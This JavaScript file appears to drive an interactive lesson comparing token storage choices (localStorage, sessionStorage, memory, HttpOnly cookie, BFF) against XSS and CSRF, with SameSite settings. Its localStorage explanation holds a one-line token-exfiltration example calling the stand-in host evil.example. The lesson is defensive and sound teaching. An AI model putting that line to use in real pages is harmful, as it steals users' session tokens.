// Token storage: an attacker with XSS on the page, and another site trying CSRF, against each place a
// browser app can keep its token; plus what each choice costs the user (reloads, tabs).
(() => {
  const { svg, esc } = APT;

  const ATTACKS = [
    "XSS reads the token",
    "XSS calls the API",
    "CSRF from evil.example",
    "survives a reload",
    "shared by all tabs",
  ];
  // for each place: [result, short word] per attack; result is good, bad or meh
  function grid(store, samesite) {
    const csrf = samesite === "None" ? ["bad", "sent!"] : samesite === "Lax" ? ["good", "blocked*"] : ["good", "blocked"];
    return {
      localStorage: [["bad", "stolen"], ["bad", "yes"], ["good", "no risk"], ["good", "yes"], ["good", "yes"]],
      sessionStorage: [["bad", "stolen"], ["bad", "yes"], ["good", "no risk"], ["good", "yes"], ["meh", "no"]],
      memory: [["meh", "harder"], ["bad", "yes"], ["good", "no risk"], ["meh", "refresh"], ["meh", "no"]],
      cookie: [["good", "HttpOnly"], ["bad", "yes"], csrf, ["good", "yes"], ["good", "yes"]],
      BFF: [["good", "not here"], ["bad", "yes"], csrf, ["good", "yes"], ["good", "yes"]],
    }[store];
  }
  const WHY = {
    localStorage: [
      "<code>fetch(\"https://evil.example/?t=\" + localStorage.getItem(\"token\"))</code>: one line of injected script sends the token away, and the attacker uses it from their own machine until it expires.",
      "Whatever the storage, script running in your page can call your API as the user while the page is open. Storage choice cannot fix XSS; only preventing XSS can.",
      "The browser never attaches localStorage to requests by itself; your code adds the header. Another site cannot make it happen, so there is no CSRF.",
      "localStorage stays until it is cleared: reloads and restarts keep the user logged in, which is also why a stolen copy is so useful.",
      "Every tab of the same origin shares localStorage.",
    ],
    sessionStorage: [
      "sessionStorage is just as readable by script: <code>sessionStorage.getItem(\"token\")</code>. It is only shorter-lived.",
      "Script in the page can call the API as the user.",
      "Not sent automatically, so no CSRF.",
      "It survives a reload of the same tab.",
      "Each tab has its own sessionStorage, so a new tab starts logged out.",
    ],
    memory: [
      "A token in a JavaScript variable (a closure, not window) is not in any storage the attacker can list. But injected script can still wrap fetch, read requests as they go, or wait for the next refresh: harder, not impossible.",
      "Script in the page can call the API as the user.",
      "Not sent automatically, so no CSRF.",
      "A reload wipes memory, so the app must get a new access token at start-up, usually from a refresh token in an HttpOnly cookie.",
      "Each tab has its own memory; each must refresh on its own.",
    ],
    cookie: [
      "An HttpOnly cookie is invisible to <code>document.cookie</code> and every other script API, so XSS cannot read it or send it away.",
      "But the browser attaches the cookie to the API calls the injected script makes, so XSS can still act as the user while the page is open.",
      "", "Cookies persist across reloads.", "All tabs share the cookie.",
    ],
    BFF: [
      "With a backend for frontend, the access and refresh tokens never reach the browser at all. The browser holds only an HttpOnly session cookie for the BFF.",
      "Script in the page can still call the BFF, which adds the token. XSS can act; it cannot take a token home.",
      "", "The BFF session cookie persists across reloads.", "All tabs share the cookie.",
    ],
  };
  const CSRF = {
    Strict: "SameSite=Strict: the browser never sends the cookie on a request that starts from another site, so evil.example's form or fetch arrives without it.",
    Lax: "SameSite=Lax: blocked on cross-site POSTs, iframes and fetches. (*) It is still sent on top-level GET links, so GET must never change anything.",
    None: "SameSite=None: the cookie goes with requests from any site, so evil.example's hidden form is sent as the user. You must add CSRF tokens or check the Origin header.",
  };

  APT.sim("u08-steal", {
    title: "an attacker against each place to keep a token",
    controls: {
      store: { label: "the token is in", pick: ["localStorage", "sessionStorage", "memory", "cookie", "BFF"], v: "localStorage" },
      samesite: { label: "cookie SameSite", pick: ["Strict", "Lax", "None"], v: "Lax" },
    },
    height: 6,
    init(v) { v.row = 0; },
    draw(v, t, W) {
      const g = grid(v.store, v.samesite), x2 = W - 8;
      let s = svg.text(8, 22, "what happens", "t-grey t-small") + svg.text(x2, 22, "result", "t-grey t-small", "end");
      ATTACKS.forEach((a, i) => {
        const y = 54 + i * 32, [res, word] = g[i], cls = res === "good" ? "t-green" : res === "bad" ? "t-red" : "t-orange";
        const inner = (v.row === i ? svg.rect(2, y - 21, W - 4, 28, "s-grey", "f-yellow") : "") +
          svg.text(8, y, a, i < 3 ? "t-ink" : "t-grey") + svg.text(x2, y, word, cls, "end");
        s += svg.hit(`r:${i}`, inner);
      });
      return s;
    },
    work(v) {
      const cookie = v.store === "cookie" || v.store === "BFF";
      const why = v.row === 2 && cookie ? CSRF[v.samesite] : WHY[v.store][v.row];
      const lines = [`<b>${esc(ATTACKS[v.row])}</b>: ${why}`];
      if (!cookie && v.row !== 2) lines.push("SameSite only matters for cookies. Tap a row to see why each result is what it is.");
      else lines.push("Green rows are safe, red are lost, orange are a trade-off. Tap a row to see why.");
      return lines;
    },
    click(v, id) { v.row = Number(id.slice(2)); },
  });
})();
